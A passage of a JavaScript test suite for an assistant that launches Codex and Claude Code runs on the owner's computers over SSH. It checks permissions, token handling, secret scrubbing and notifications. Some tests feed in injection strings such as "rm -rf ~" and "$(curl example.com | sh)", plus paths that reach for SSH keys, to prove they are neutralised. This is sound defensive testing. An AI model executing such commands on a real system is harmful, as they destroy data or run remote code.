  for (const path of [join(data, "computers", "macbook.key"), join(data, "computers", "macbook.key.pub"), join(data, "computers", "computers.json"), "/etc/hosts"]) {
    await assert.rejects(writeMessageAttachment(outbox, { title: "x", format: "file", path }), /Unsupported file/, `the attachment writer sends ${path}`);
  }
  assert.deepEqual(await readdir(outbox), ["connect-macbook.command"]);
});

test("every SSH call is the fixed list of options and the one fixed command, and nothing from the brief, the folder, a session or a token reaches any argument list or environment", async t => {
  const { data, machines, time, credentials, use, connect, allow } = await bench(t);
  await credentials.save("CLAUDE_CODE_OAUTH_TOKEN", tokenValue);
  await connect();
  await allow("macbook", "full");
  await allow("this-mac", "full");
  const first = await use("agent_run_start", { agent: "claude", computer: "macbook", folder, brief });
  machines.end(macbook.address, first.run, { output: JSON.stringify({ type: "result", is_error: false, result: "Done.", session_id: session }) });
  time.now += 2 * minute;
  assert.equal((await use("agent_run_status", { run: first.run })).state, "finished");
  const second = await use("agent_run_start", { agent: "claude", computer: "macbook", folder, brief: `${brief} Then run the linter.`, continues: first.run });
  assert.equal(pieces(machines.scripts("start").at(-1).input).session, session);
  await use("agent_run_stop", { run: second.run });
  await use("agent_run_start", { agent: "claude", folder, brief });

  const remote = machines.calls.filter(item => item.file === "/usr/bin/ssh");
  assert.deepEqual(remote.map(item => kindOf(item.input)), ["probe", "start", "status", "start", "stop"]);
  for (const item of remote) assert.deepEqual(item.args, sshArguments(data, macbook));
  const local = machines.calls.filter(item => item.file === "/bin/sh");
  assert.ok(local.length >= 1);
  for (const item of local) assert.deepEqual(item.args, ["-s"], "this Mac runs the same script through the same shell with no other argument");
  assert.deepEqual([...new Set(machines.calls.map(item => item.file))].sort(), ["/bin/sh", "/usr/bin/ssh", "/usr/bin/ssh-keygen"]);
  assert.deepEqual(machines.scripts("start").map(item => item.via), ["start", "start", "start"], "a run is started through the process function that detaches it");
  for (const item of machines.calls) {
    const line = item.args.join(" ");
    for (const given of [brief, "checkout", folder, "Projects", session, tokenValue, first.run, second.run]) assert.ok(!line.includes(given), `an argument list carries ${given}`);
    assert.deepEqual(Object.keys(item.env).sort(), ["HOME", "PATH", "SHELL", "USER"], "a process is given a small environment of its own");
    assert.ok(!JSON.stringify(item.env).includes("model-key") && !JSON.stringify(item.env).includes(tokenValue), "and never the assistant's own keys or a saved value");
  }
});

test("the script is one fixed text whose only variable parts are base64 literals that decode to the run id, agent, access, folder, session, token and brief", async t => {
  const { machines, use, allow } = await bench(t);
  await allow("this-mac", "full");
  const awkward = "Fix it'; rm -rf ~ #\n$(curl example.com | sh) `id` \"quoted\" and a long tail so it is a real brief.";
  const one = await use("agent_run_start", { agent: "codex", folder, brief, access: "read" });
  const two = await use("agent_run_start", { agent: "claude", folder: "~/Projects/my-app/packages/web app", brief: awkward });
  const [first, second] = machines.scripts("start").map(item => item.input);
  assert.match(one.run, /^[a-z0-9]{10}$/);
  assert.notEqual(one.run, two.run);
  assert.equal(withoutLiterals(first), withoutLiterals(second), "two runs differ only inside their literals");
  assert.ok(first.split("\n").every(line => !line.startsWith("#")), "the script holds no comment line");
  assert.deepEqual(pieces(first), { run: one.run, agent: "codex", access: "read", folder, session: "", token: "" });
  assert.deepEqual(pieces(second), { run: two.run, agent: "claude", access: "full", folder: "~/Projects/my-app/packages/web app", session: "", token: "" });
  assert.equal(written(first, "brief"), brief);
  assert.equal(written(second, "brief"), awkward.trim(), "a brief full of shell characters arrives as it was written");
  assert.ok(!second.includes("rm -rf") && !second.includes("curl") && !second.includes("web app"), "and none of it is in the script outside its literal");
  for (const [found] of second.matchAll(/@[A-Z]+@/g)) assert.fail(`the script still holds the placeholder ${found}`);

  const wrapper = written(first, "wrapper");
  assert.equal(wrapper, written(second, "wrapper"), "the wrapper that runs the agent is the same for every run");
  const lines = wrapper.split("\n");
  for (const expected of [
    'codex:read) set -- exec -s read-only --skip-git-repo-check --json -o "$AA_DIR/last" ;;',
    'codex:edit) set -- exec -s workspace-write --skip-git-repo-check --json -o "$AA_DIR/last" ;;',
    'codex:full) set -- exec -s danger-full-access --skip-git-repo-check --json -o "$AA_DIR/last" ;;',
    "claude:read) set -- -p --output-format json --permission-mode dontAsk --tools Read,Glob,Grep,Skill --strict-mcp-config ;;",
    "claude:edit) set -- -p --output-format json --permission-mode acceptEdits ;;",
    "claude:full) set -- -p --output-format json --permission-mode bypassPermissions ;;",
    'codex:again) set -- "$@" resume "$AA_SESSION" - ;;',
    'codex:) set -- "$@" - ;;',
    'claude:again) set -- "$@" --resume "$AA_SESSION" ;;',
    '"$AA_PROGRAM" "$@" < "$AA_DIR/brief" > "$AA_DIR/output" 2> "$AA_DIR/errors"',
    'mv "$AA_DIR/exit.part" "$AA_DIR/exit"',
  ]) assert.ok(lines.includes(expected), `the wrapper lacks: ${expected}`);
  assert.ok(first.includes('cd "$aa_folder"') && first.includes('nohup /bin/sh "$aa_dir/wrapper" </dev/null >/dev/null 2>&1 &'), "the agent is started in the folder, detached from the call that started it");
  assert.ok(first.includes('mkdir "$aa_dir" && chmod 700 "$aa_dir"'), "in a run folder of its own that only its owner can open");

  for (const bad of ["~/Projects/my-app\nrm -rf", "~/Projects/my-app\0", "Projects/my-app", "~/Projects/../.ssh", "/", "~sam/Projects"]) {
    assert.ok((await use("agent_run_start", { agent: "codex", folder: bad, brief })).error, `the folder ${JSON.stringify(bad)} is refused`);
    assert.ok((await use("agent_folder_allow", { computer: "this-mac", folder: bad, access: "read" })).error);
  }
  assert.equal(machines.scripts("start").length, 2);
  assert.throws(() => use("agent_run_start", { agent: "codex", folder, brief: "Too short." }), "a brief under 20 characters is not a brief");
  assert.throws(() => use("agent_run_start", { agent: "codex", folder, brief: "x".repeat(20_001) }));
  assert.throws(() => use("agent_run_start", { agent: "gemini", folder, brief }));
});

test("a folder must be allowed before a run, allowing one asks first, and a run can use less than its folder's level and never more", async t => {
  const { data, machines, state, asked, answers, use, connect } = await bench(t);
  await connect();
  assert.match((await use("agent_run_start", { agent: "codex", folder, brief })).error, /has not been allowed on this-mac/);

  answers.ask = false;
  asked.length = 0;
  assert.deepEqual(await use("agent_folder_allow", { computer: "this-mac", folder, access: "edit" }), { error: "Alex's own texts do not say that." });
  assert.deepEqual(asked, ["Let Codex and Claude Code work in the folder ~/Projects/my-app on this-mac with edit access, which means the agent can change files inside that folder"]);
  assert.equal(state.autonomy?.settings?.agentFolders, undefined);
  answers.ask = true;
  assert.deepEqual(await use("agent_folder_allow", { computer: "this-mac", folder: "~/Projects//my-app/", access: "edit" }),
    { allowed: true, computer: "this-mac", folder, access: "edit", means: "the agent can change files inside that folder" });
  assert.deepEqual(state.autonomy.settings.agentFolders, [{ computer: "this-mac", folder, access: "edit" }]);
  assert.equal(settingsSchema.safeParse(state.autonomy.settings).success, true, "the record is a setting the saved state accepts");

  assert.match((await use("agent_run_start", { agent: "codex", folder, brief, access: "full" })).error, /allowed edit access, and full is more than that/);
  assert.equal(machines.scripts("start").length, 0);
  assert.equal((await use("agent_run_start", { agent: "codex", folder, brief })).access, "edit", "left out, the access is the folder's own level");
  assert.equal((await use("agent_run_start", { agent: "codex", folder: `${folder}/packages/web`, brief, access: "read" })).access, "read", "a folder inside an allowed one is covered, at a lower level when asked");
  assert.match((await use("agent_run_start", { agent: "codex", folder: "~/Projects/my-app-two", brief })).error, /has not been allowed/);
  assert.match((await use("agent_run_start", { agent: "codex", computer: "macbook", folder, brief })).error, /has not been allowed on macbook/, "a level is for one computer");
  assert.match((await use("agent_folder_allow", { computer: "laptop", folder, access: "read" })).error, /No computer is connected/);
  assert.match((await use("agent_folder_allow", { computer: "this-mac", folder: join(data, "computers"), access: "read" })).error, /assistant's own keys and settings/);

  await use("agent_folder_allow", { computer: "this-mac", folder, access: "read" });
  assert.deepEqual(state.autonomy.settings.agentFolders, [{ computer: "this-mac", folder, access: "read" }], "allowing a folder again replaces its level");
  assert.match((await use("agent_run_start", { agent: "codex", folder, brief, access: "edit" })).error, /allowed read access/);
  assert.deepEqual(await use("agent_folder_allow", { computer: "this-mac", folder, access: "none" }), { withdrawn: true, computer: "this-mac", folder });
  assert.match(asked.at(-1), /^Stop letting Codex and Claude Code work in the folder/);
  assert.match((await use("agent_run_start", { agent: "codex", folder, brief })).error, /has not been allowed/);
  assert.match((await use("agent_folder_allow", { computer: "this-mac", folder, access: "none" })).error, /nothing to withdraw/);

  state.autonomy.settings.agentFolders = Array.from({ length: 50 }, (_, index) => ({ computer: "this-mac", folder: `/srv/app-${index}`, access: "read" }));
  assert.match((await use("agent_folder_allow", { computer: "this-mac", folder, access: "read" })).error, /50 allowed folders is the most/);
  assert.equal(settingsSchema.safeParse({ agentFolders: state.autonomy.settings.agentFolders }).success, true);
  assert.equal(settingsSchema.safeParse({ agentFolders: [...state.autonomy.settings.agentFolders, { computer: "this-mac", folder, access: "read" }] }).success, false);
  assert.equal(settingsSchema.safeParse({ agentFolders: [{ computer: "this-mac", folder, access: "root" }] }).success, false);
  assert.equal(settingsSchema.safeParse({ agentFolders: [{ computer: "this-mac", folder: "relative/path", access: "read" }] }).success, false);
});

test("a run is refused when the agent is not installed, the folder is missing, the computer's own Codex rules would widen it or the computer cannot be reached, and four runs is the most at once", async t => {
  const { machines, time, use, connect, allow, records } = await bench(t);
  await connect();
  await allow("macbook", "edit");
  const mac = machines.computer(macbook.address);
  const start = (extra = {}) => use("agent_run_start", { agent: "codex", computer: "macbook", folder, brief, ...extra });
  mac.agents = { claude: "2.0.0 (Claude Code)" };
  assert.match((await start()).error, /^Codex is not installed on that computer/);
  mac.agents = { codex: "codex-cli 1.2.3", claude: "2.0.0 (Claude Code)" };
  mac.folders = ["~/Projects/other"];
  assert.equal((await start()).error, "There is no folder at that path on that computer.");
  mac.folders = null;
  mac.forcesFull = true;
  assert.match((await start()).error, /requirements file.*was not started/);
  mac.forcesFull = false;
  mac.reachable = false;
  assert.match((await start()).error, /did not answer.*Nothing was started\.$/);
  mac.reachable = true;
  await assert.rejects(records(), "a run that never started is not recorded");

  const going = [];
  for (let count = 0; count < 4; count++) going.push((await start()).run);
  assert.equal(new Set(going).size, 4);
  assert.deepEqual(await start(), { error: "Four runs are already going. Wait for one to end, or stop one." });
  assert.equal(machines.scripts("start").length, 4 + 4, "the fifth run reached no computer");
  machines.end(macbook.address, going[0], { last: "Done." });
  time.now += 2 * minute;
  assert.equal((await use("agent_run_status", { run: going[0] })).state, "finished");
  assert.ok((await start()).run, "a place is free once a run has ended");
});

test("a run is started, watched, listed and stopped, and its record on this Mac is private and holds no message", async t => {
  const { data, machines, time, use, allow, records } = await bench(t);
  await allow("this-mac", "edit");
  const started = await use("agent_run_start", { agent: "codex", folder, brief });
  assert.deepEqual(started, { run: started.run, agent: "codex", computer: "this-mac", folder, access: "edit", started: new Date(evening).toISOString() });
  assert.equal(await modeOf(join(data, "agent-runs.json")), 0o600);
  assert.deepEqual((await readdir(data)).filter(name => name.includes("tmp")), [], "the record is written whole, through a draft that is renamed");
  assert.deepEqual(await records(), [{ id: started.run, agent: "codex", computer: "this-mac", folder, access: "edit", started: evening, state: "running", reached: evening, about: brief }]);

  time.now += 5 * minute;
  assert.deepEqual(await use("agent_run_status", { run: started.run }), { run: started.run, agent: "codex", computer: "this-mac", folder, access: "edit", state: "running",
    started: new Date(evening).toISOString(), ranFor: "5 minutes", about: brief });
  assert.deepEqual(runsAsked(machines.scripts("status").at(-1).input), [started.run]);

  const long = `Fixed the checkout total. ${"All 212 tests pass. ".repeat(900)}`;
  machines.end("local", started.run, { seconds: 431, last: long, output: `${JSON.stringify({ type: "thread.started", thread_id: session })}\n${JSON.stringify({ type: "turn.completed" })}\n` });
  time.now += 5 * minute;
  const ended = await use("agent_run_status", { run: started.run });
  assert.equal(ended.state, "finished");
  assert.equal(ended.ranFor, "7 minutes", "how long it ran is what its own computer measured");
  assert.equal(ended.lastMessage.length, 12_000, "a long closing message is cut at 12,000 characters");
  assert.ok(long.startsWith(ended.lastMessage));
  assert.equal(ended.summary, long.replace(/\s+/g, " ").slice(0, 300));
  const [kept] = await records();
  assert.deepEqual([kept.state, kept.session, kept.ended, kept.summary.length], ["finished", session, evening + 431_000, 300]);
  assert.ok(!JSON.stringify(kept).includes("All 212 tests pass. All 212 tests pass. ".repeat(8)), "the record keeps a short summary and never the message");

  const other = await use("agent_run_start", { agent: "claude", folder, brief: "Review the checkout module and list what looks fragile.", access: "read" });
  const listed = await use("agent_run_list", {});
  assert.deepEqual(listed.runs.map(item => [item.run, item.state, item.agent, item.access]), [[other.run, "running", "claude", "read"], [started.run, "finished", "codex", "edit"]]);
  for (const item of listed.runs) assert.deepEqual(Object.keys(item).filter(field => /message|summary/i.test(field)), [], "a list carries no message");

  assert.deepEqual(await use("agent_run_stop", { run: other.run }), { run: other.run, state: "stopped", ranFor: "1 second", note: "Whatever it had already changed in the folder is still there." });
  assert.equal(pieces(machines.scripts("stop").at(-1).input).run, other.run);
  assert.ok(machines.scripts("stop").at(-1).input.includes('kill -s "$1" -- "-$aa_group"'), "stopping signals the run's whole process group");
  assert.equal(machines.computer("local").runs.get(other.run).state, "stopped");
  assert.match((await use("agent_run_stop", { run: other.run })).error, /not going\. It stopped/);
  assert.equal((await use("agent_run_status", { run: other.run })).state, "stopped");
  assert.match((await use("agent_run_stop", { run: "zzzzzzzzzz" })).error, /No run has that id/);
  assert.match((await use("agent_run_status", { run: "zzzzzzzzzz" })).error, /No run has that id/);
  assert.throws(() => use("agent_run_status", { run: "../../etc" }));
  assert.deepEqual(await (await bench(t)).use("agent_run_list", {}), { runs: [] });
});

test("how a run ended is read from the agent's own output: a Codex failure names what Codex said, and a Claude Code error counts as failed even with a clean exit", async t => {
  const { machines, time, use, allow, records } = await bench(t);
  await allow("this-mac", "full");
  const refusal = JSON.stringify({ type: "error", status: 400, error: { type: "invalid_request_error", message: "The 'sample-model' model is not supported with this account." } });
  const codex = await use("agent_run_start", { agent: "codex", folder, brief });
  machines.end("local", codex.run, { code: 0, seconds: 4, last: "An older success message.", errors: "a line of noise\n", output: [{ type: "thread.started", thread_id: session },
    { type: "item.completed", item: { id: "item_0", type: "error", message: "A setting was ignored." } }, { type: "turn.started" }, { type: "error", message: refusal },
    { type: "turn.failed", error: { message: refusal } }].map(event => JSON.stringify(event)).join("\n") + "\n" });
  const claude = await use("agent_run_start", { agent: "claude", folder, brief });
  machines.end("local", claude.run, { code: 0, seconds: 2, output: JSON.stringify({ type: "result", subtype: "success", is_error: true, result: "Not logged in · Please run /login", session_id: session }) });
  const silent = await use("agent_run_start", { agent: "claude", folder, brief });
  machines.end("local", silent.run, { code: 127, seconds: 1, output: "", errors: "first\nsecond\nthird\nclaude: command failed\n" });
  const vanished = await use("agent_run_start", { agent: "codex", folder, brief });
  machines.computer("local").runs.delete(vanished.run);
  time.now += 2 * minute;
  assert.deepEqual([(await use("agent_run_status", { run: codex.run })).state, (await use("agent_run_status", { run: codex.run })).lastMessage],
    ["failed", "The 'sample-model' model is not supported with this account."]);
  assert.deepEqual([(await use("agent_run_status", { run: claude.run })).state, (await use("agent_run_status", { run: claude.run })).lastMessage], ["failed", "Not logged in · Please run /login"]);
  assert.deepEqual([(await use("agent_run_status", { run: silent.run })).state, (await use("agent_run_status", { run: silent.run })).lastMessage], ["failed", "second\nthird\nclaude: command failed"]);
  const gone = await use("agent_run_status", { run: vanished.run });
  assert.deepEqual([gone.state, gone.summary], ["failed", "The run's files are gone from that computer."]);
  assert.deepEqual((await records()).map(item => item.session), [session, session, undefined, undefined], "a session is kept only when the agent's output named one");
  assert.equal(machines.scripts("status").length, 1, "one call read all four, and an ended run is not read again while its message is at hand");
});

test("a follow-up continues the earlier run's own session, only on the same computer, in the same folder, with the same agent, and only once that run has ended", async t => {
  const { machines, time, use, connect, allow, records } = await bench(t);
  await connect();
  await allow("this-mac", "edit");
  await allow("this-mac", "edit", "~/Projects/other");
  await allow("macbook", "edit");
  const first = await use("agent_run_start", { agent: "codex", folder, brief });
  assert.match((await use("agent_run_start", { agent: "codex", folder, brief, continues: first.run })).error, /still going/);
  machines.end("local", first.run, { last: "Fixed.", output: `${JSON.stringify({ type: "thread.started", thread_id: session })}\n` });
  time.now += 2 * minute;
  await use("agent_run_status", { run: first.run });

  const mismatch = /same computer, in the same folder, with the same agent/;
  assert.match((await use("agent_run_start", { agent: "claude", folder, brief, continues: first.run })).error, mismatch);
  assert.match((await use("agent_run_start", { agent: "codex", folder: "~/Projects/other", brief, continues: first.run })).error, mismatch);
  assert.match((await use("agent_run_start", { agent: "codex", computer: "macbook", folder, brief, continues: first.run })).error, mismatch);
  assert.match((await use("agent_run_start", { agent: "codex", folder, brief, continues: "zzzzzzzzzz" })).error, /No run has that id/);
  assert.equal(machines.scripts("start").length, 1);

  const next = await use("agent_run_start", { agent: "codex", folder, brief: "Also update the changelog for that fix.", continues: first.run, access: "read" });
  const script = machines.scripts("start").at(-1).input;
  assert.deepEqual(pieces(script), { run: next.run, agent: "codex", access: "read", folder, session, token: "" });
  assert.equal(written(script, "brief"), "Also update the changelog for that fix.");
  assert.equal((await records()).at(-1).continues, first.run);
  assert.equal((await use("agent_run_list", {})).runs[0].continues, first.run);

  machines.end("local", next.run, { last: "Done.", output: "{\"type\":\"thread.started\",\"thread_id\":\"; rm -rf ~\"}\n" });
  time.now += 2 * minute;
  await use("agent_run_status", { run: next.run });
  assert.match((await use("agent_run_start", { agent: "codex", folder, brief, continues: next.run })).error, /left no session to continue/, "a session id that is not a plain id is never used");
});

test("a saved Claude Code token reaches a Claude Code run through the script and its process environment, is given to no Codex run, and is written to no file", async t => {
  const { data, machines, credentials, use, connect, allow } = await bench(t);
  await connect();
  await allow("macbook", "edit");
  await use("agent_run_start", { agent: "claude", computer: "macbook", folder, brief });
  assert.equal(pieces(machines.scripts("start").at(-1).input).token, "", "with no token saved, none is sent");
  await credentials.save("CLAUDE_CODE_OAUTH_TOKEN", tokenValue);
  const claude = await use("agent_run_start", { agent: "claude", computer: "macbook", folder, brief });
  const script = machines.scripts("start").at(-1).input;
  assert.equal(pieces(script).token, tokenValue);
  assert.ok(!script.includes(tokenValue), "the token is in the script only inside its literal");
  assert.deepEqual(script.split("\n").filter(line => line.includes("aa_token")).map(withoutLiterals), ["aa_token=$(aa_value '')", 'if [ -n "$aa_token" ]; then',
    'CLAUDE_CODE_OAUTH_TOKEN="$aa_token" nohup /bin/sh "$aa_dir/wrapper" </dev/null >/dev/null 2>&1 &'], "it is decoded into a variable and given to the one process, and no line writes it anywhere");
  assert.ok(!written(script, "wrapper").includes("TOKEN") && !written(script, "brief").includes(tokenValue), "the two files the script writes on that computer do not hold it");
  await use("agent_run_start", { agent: "codex", computer: "macbook", folder, brief });
  assert.equal(pieces(machines.scripts("start").at(-1).input).token, "", "Codex is given no credential");

  const holding = [];
  for (const name of await readdir(data, { recursive: true })) {
    const file = join(data, name);
    if ((await stat(file)).isFile() && (await readFile(file, "utf8")).includes(tokenValue)) holding.push(name);
  }
  assert.deepEqual(holding, ["credentials.json"], "on this Mac it is in the saved keys file and nowhere else");
  assert.ok(!JSON.stringify(await use("agent_run_status", { run: claude.run })).includes(tokenValue));
});

test("what an agent wrote is scrubbed of saved values before the assistant, the record or the owner sees it", async t => {
  const { data, machines, time, credentials, agents, use, allow } = await bench(t);
  await credentials.save("STRIPE_KEY", "stripe-live-value-0123456789abcdef");
  await allow("this-mac", "full");
  const started = await use("agent_run_start", { agent: "codex", folder, brief: `${brief} The key is stripe-live-value-0123456789abcdef if you need it.` }, "goal");
  machines.end("local", started.run, { last: "Deployed. I used the key stripe-live-value-0123456789abcdef from the environment." });
  time.now += 2 * minute;
  const status = await use("agent_run_status", { run: started.run }, "goal");
  assert.equal(status.lastMessage, "Deployed. I used the key [STRIPE_KEY] from the environment.");
  assert.equal(status.summary, status.lastMessage);
  assert.match(status.about, /The key is \[STRIPE_KEY\] if you need it\.$/);
  const [told] = await agents.finished();
  assert.ok(told.facts.some(fact => fact.includes("I used the key [STRIPE_KEY]")));
  assert.ok(!JSON.stringify(told).includes("stripe-live-value") && !(await readFile(join(data, "agent-runs.json"), "utf8")).includes("stripe-live-value"));
  assert.equal(written(machines.scripts("start")[0].input, "brief").includes("stripe-live-value"), true, "the brief itself reaches the agent as Alex's assistant wrote it");
});

test("running runs are looked in on at most once a minute with one call for each computer", async t => {
  const { machines, time, agents, use, connect, allow } = await bench(t);
  await connect();
  await allow("this-mac", "edit");
  await allow("macbook", "edit");
  const here = [await use("agent_run_start", { agent: "codex", folder, brief }), await use("agent_run_start", { agent: "claude", folder, brief })];
  const there = await use("agent_run_start", { agent: "codex", computer: "macbook", folder, brief });
  const statusCalls = () => machines.scripts("status").map(item => [item.file, runsAsked(item.input).sort()]);
  await agents.check();
  assert.deepEqual(statusCalls().sort(), [["/bin/sh", here.map(item => item.run).sort()], ["/usr/bin/ssh", [there.run]]]);
  time.now += 20_000;
  await agents.check();
  await agents.check();
  assert.equal(machines.scripts("status").length, 2, "within the minute nothing is asked again");
  time.now += 45_000;
  await agents.check();
  assert.equal(machines.scripts("status").length, 4);
  assert.deepEqual(await agents.finished(), []);
  for (const item of here) machines.end("local", item.run, { last: "Done." });
  machines.end(macbook.address, there.run, { last: "Done." });
  time.now += 2 * minute;
  await agents.check();
  time.now += 2 * minute;
  await agents.check();
  assert.equal(machines.scripts("status").length, 6, "with nothing left running, no computer is called");
  const pending = await agents.finished();
  assert.equal(pending.length, 3);
  assert.deepEqual(await agents.finished(), pending, "reading the pending notices does not claim them");
  const first = pending[0].id;
  assert.deepEqual(await Promise.all([agents.claimNotice(first), agents.claimNotice(first)]), [true, false]);
  assert.equal((await agents.finished()).length, 2);
  assert.equal((await use("agent_run_status", { run: first })).notice.outcome, "unknown");
});

test("a run that finishes produces one text to the owner, written by the assistant from the run's facts and the agent's last message, through the same path as a scheduled result", async t => {
  const home = await household(t, { replies: [
    loadSkill("k1"),
    call("agent_folder_allow", { computer: "this-mac", folder, access: "edit" }, "a1"),
    call("agent_run_start", { agent: "codex", folder, brief }, "s1"),
    { content: "Codex has started on the checkout test in my-app with edit access. I’ll text you when it ends." },
  ] });
  const { data, machines, time, credentials, worker, seen, sent, replies, settings, records, judged } = home;
  await credentials.save("NPM_TOKEN", "npm-token-value-abcdef0123456789");
  await worker.receive(6, "Let Codex work in ~/Projects/my-app on this Mac with edit access, and have it fix the failing checkout test.");
  assert.deepEqual(agentTools(seen[0]), [], "no agent tool is offered until the skill that names them is in use");
  assert.deepEqual(agentTools(seen[1]), codingSkillTools, "in a conversation the skill brings all its public tools");
  assert.deepEqual(lastResult(seen[2]), { allowed: true, computer: "this-mac", folder, access: "edit", means: "the agent can change files inside that folder" });
  assert.equal(judged.length, 1, "allowing the folder was checked against Alex's own text");
  assert.deepEqual(await settings(), { agentFolders: [{ computer: "this-mac", folder, access: "edit" }] }, "the level is kept in the assistant's saved settings");
  const started = lastResult(seen[3]);
  assert.deepEqual(Object.keys(started), ["run", "agent", "computer", "folder", "access", "started"]);
  assert.deepEqual(sent, ["coding-agents loaded", "Codex has started on the checkout test in my-app with edit access. I’ll text you when it ends."]);

  await worker.tick();
  time.now += 12 * minute;
  await worker.tick();
  assert.equal(sent.length, 2, "while the run goes on, nothing more is sent");
  assert.equal(seen.length, 4, "and no model call is made");

  machines.end("local", started.run, { seconds: 1380, last: "Fixed the rounding bug in checkout/total.js. All 212 tests pass. I published with npm-token-value-abcdef0123456789 and did not push." });
  replies.push({ content: "Codex finished in my-app after 23 minutes: it fixed a rounding bug in checkout/total.js and all 212 tests pass. Nothing was pushed." });
  time.now += 12 * minute;
  await worker.tick();
  assert.deepEqual(sent.slice(2), ["Codex finished in my-app after 23 minutes: it fixed a rounding bug in checkout/total.js and all 212 tests pass. Nothing was pushed."]);
  const asked = seen.at(-1);
  assert.deepEqual(asked.tools, [], "the text is written with no tools on offer");
  const note = asked.messages.at(-1).content;
  assert.match(note, /^This note is from the runtime, not from Alex\. Write the one text he should get right now\./);
  assert.ok(note.includes(`The Codex run ${started.run} that Alex had you start in the folder ~/Projects/my-app on this Mac has finished after 23 minutes.`));
  assert.ok(note.includes(`It was asked to: ${brief}`) && note.includes("It ran with edit access."));
  assert.ok(note.includes("All 212 tests pass. I published with [NPM_TOKEN] and did not push."), "the agent's last message is given, with the saved value scrubbed");
  assert.ok(!JSON.stringify(seen).includes("npm-token-value"));
  assert.deepEqual((await records()).map(item => [item.state, item.told, item.notice]), [["finished", true,
    { claimedAt: time.now, settledAt: time.now, outcome: "accepted", totalParts: 1, acceptedParts: 1 }]]);
  assert.match(await readFile(join(data, "transcript.jsonl"), "utf8"), /You sent the next message on your own.*Codex finished in my-app after 23 minutes/s, "and the conversation remembers the text was sent unasked");

  time.now += 5 * minute;
  await worker.tick();
  time.now += 5 * minute;
  await worker.tick();
  assert.equal(sent.length, 3, "one skill notice, the start reply, and one completion");
  assert.equal(seen.length, 5);
});

test("an interrupted draft stays pending, while an ambiguous send is not replayed after restart", async t => {
  const { assistant, direct, machines, time, worker, restart, records, sent } = await household(t);
  await direct("agent_folder_allow", { computer: "this-mac", folder, access: "edit" }, "conversation");
  const started = await direct("agent_run_start", { agent: "codex", folder, brief });
  machines.end("local", started.run, { last: "Checked the fixture and finished." });
  time.now += 2 * minute;

  const preparing = Promise.withResolvers();
  const release = Promise.withResolvers();
  assistant.say = async () => {
    preparing.resolve();
    return release.promise;
  };
  const tick = worker.tick();
  await preparing.promise;
  assert.deepEqual((await direct("agent_run_status", { run: started.run })).notice, { outcome: "pending" });
  const shuttingDown = worker.shutdown();
  release.resolve("The finished run is ready.");
  await tick;
  assert.deepEqual(await shuttingDown, { disposition: "drained" });
  assert.equal((await records())[0].notice, undefined);
  assert.deepEqual(sent, []);

  let attempts = 0;
  assistant.say = async () => "The finished run is ready.";
  const restarted = restart({ send: async () => {
    attempts++;
    const { notice } = (await records())[0];
    assert.deepEqual(notice, { claimedAt: time.now });
    throw new Error("Messages did not confirm this send.");
  } });
  await restarted.tick();
  assert.deepEqual((await records())[0].notice, {
    claimedAt: time.now, settledAt: time.now, outcome: "unknown", totalParts: 1, acceptedParts: 0,
  });
  assert.deepEqual(await restarted.shutdown(), { disposition: "drained" });
  await restart({ send: async () => { attempts++; } }).tick();
  assert.equal(attempts, 1);
  assert.deepEqual((await direct("agent_run_status", { run: started.run })).notice, {
    outcome: "unknown", at: new Date(time.now).toISOString(), totalParts: 1, acceptedParts: 0,
  });
});

test("an unreachable computer leaves the run running, and after 24 hours without reaching it the run is marked lost and the owner is told once", async t => {
  const { machines, time, worker, sent, seen, records, direct } = await household(t);
  await direct("computer_connect", macbook, "conversation");
  await direct("agent_folder_allow", { computer: "macbook", folder, access: "edit" }, "conversation");
  const started = await direct("agent_run_start", { agent: "claude", computer: "macbook", folder, brief });
  const mac = machines.computer(macbook.address);
  time.now += 2 * minute;
  await worker.tick();
  const lastSeen = time.now;
  mac.reachable = false;
  for (const wait of [2 * minute, 6 * hour, 17 * hour]) {
    time.now += wait;
    await worker.tick();
  }
  assert.deepEqual((await records()).map(item => [item.state, item.reached]), [["running", lastSeen]], "23 hours out of reach, it is still counted as running");
  const unseen = await direct("agent_run_status", { run: started.run });
  assert.equal(unseen.state, "running");
  assert.match(unseen.note, /^macbook could not be reached just now, so this is the state when it last answered/);
  assert.match((await direct("agent_run_stop", { run: started.run }, "conversation")).error, /did not answer.*The run was not stopped\.$/);
  assert.deepEqual(sent, []);

  mac.reachable = true;
  time.now += 2 * minute;
  await worker.tick();
  const seenAgain = time.now;
  assert.deepEqual((await records()).map(item => [item.state, item.reached]), [["running", seenAgain]], "an answer starts the 24 hours again");
  mac.reachable = false;
  time.now += 23 * hour;
  await worker.tick();
  assert.equal((await records())[0].state, "running");
  assert.deepEqual(sent, []);
  assert.equal(seen.length, 0);

  time.now += 61 * minute;
  await worker.tick();
  assert.deepEqual((await records()).map(item => [item.state, item.told, item.ended]), [["lost", true, time.now]]);
  assert.deepEqual(sent, ["I lost sight of the Claude Code run in the folder ~/Projects/my-app on macbook: that computer has been out of reach for 24 hours. It may still be going there."],
    "with no usable words from the model, the plain text goes out");
  assert.match(seen[0].messages.at(-1).content, new RegExp(`The Claude Code run ${started.run} in the folder ~/Projects/my-app on macbook has been out of reach for 24 hours`));
  const calls = machines.calls.length;
  for (const wait of [2 * minute, hour, 30 * hour]) {
    time.now += wait;
    await worker.tick();
  }
  assert.equal(sent.length, 1, "the owner is told once");
  assert.equal(machines.calls.length, calls, "and a lost run is not looked for again");
  assert.deepEqual([(await direct("agent_run_status", { run: started.run })).state, (await direct("agent_run_list", {})).runs[0].state], ["lost", "lost"]);
  assert.ok((await direct("agent_run_start", { agent: "claude", folder, brief })).error, "this Mac was never allowed that folder, so the lost run changed nothing there");
});

test("background work is offered the tools that start, check and list runs and none that connect, allow, remove or stop, and a run it starts is announced when it ends", async t => {
  const { tools } = await bench(t);
  assert.deepEqual(Object.keys(tools("conversation")), everyTool);
  for (const kind of ["goal", "sweep", "nightly", "scheduled"]) assert.deepEqual(Object.keys(tools(kind)), backgroundTools, kind);

  const home = await household(t, { withAutonomy: true, replies: [
    loadSkill("k1"),
    call("agent_folder_allow", { computer: "this-mac", folder, access: "edit" }, "a1"),
    call("goal_start", { title: "Checkout fix", objective: "Codex has been started on the failing checkout test in my-app.", notes: "The folder is allowed at edit. No run is started yet.", text: "On it. I’ll text you when Codex is done." }, "g1"),
    call("agent_folder_allow", { computer: "this-mac", folder, access: "full" }, "a2"),
    call("agent_run_start", { agent: "codex", folder, brief, access: "full" }, "s1"),
    call("agent_run_start", { agent: "codex", folder, brief }, "s2"),
    call("goal_progress", { status: "done", notes: "The run is going.", text: "Codex is working on the checkout test now." }, "p1"),
  ] });
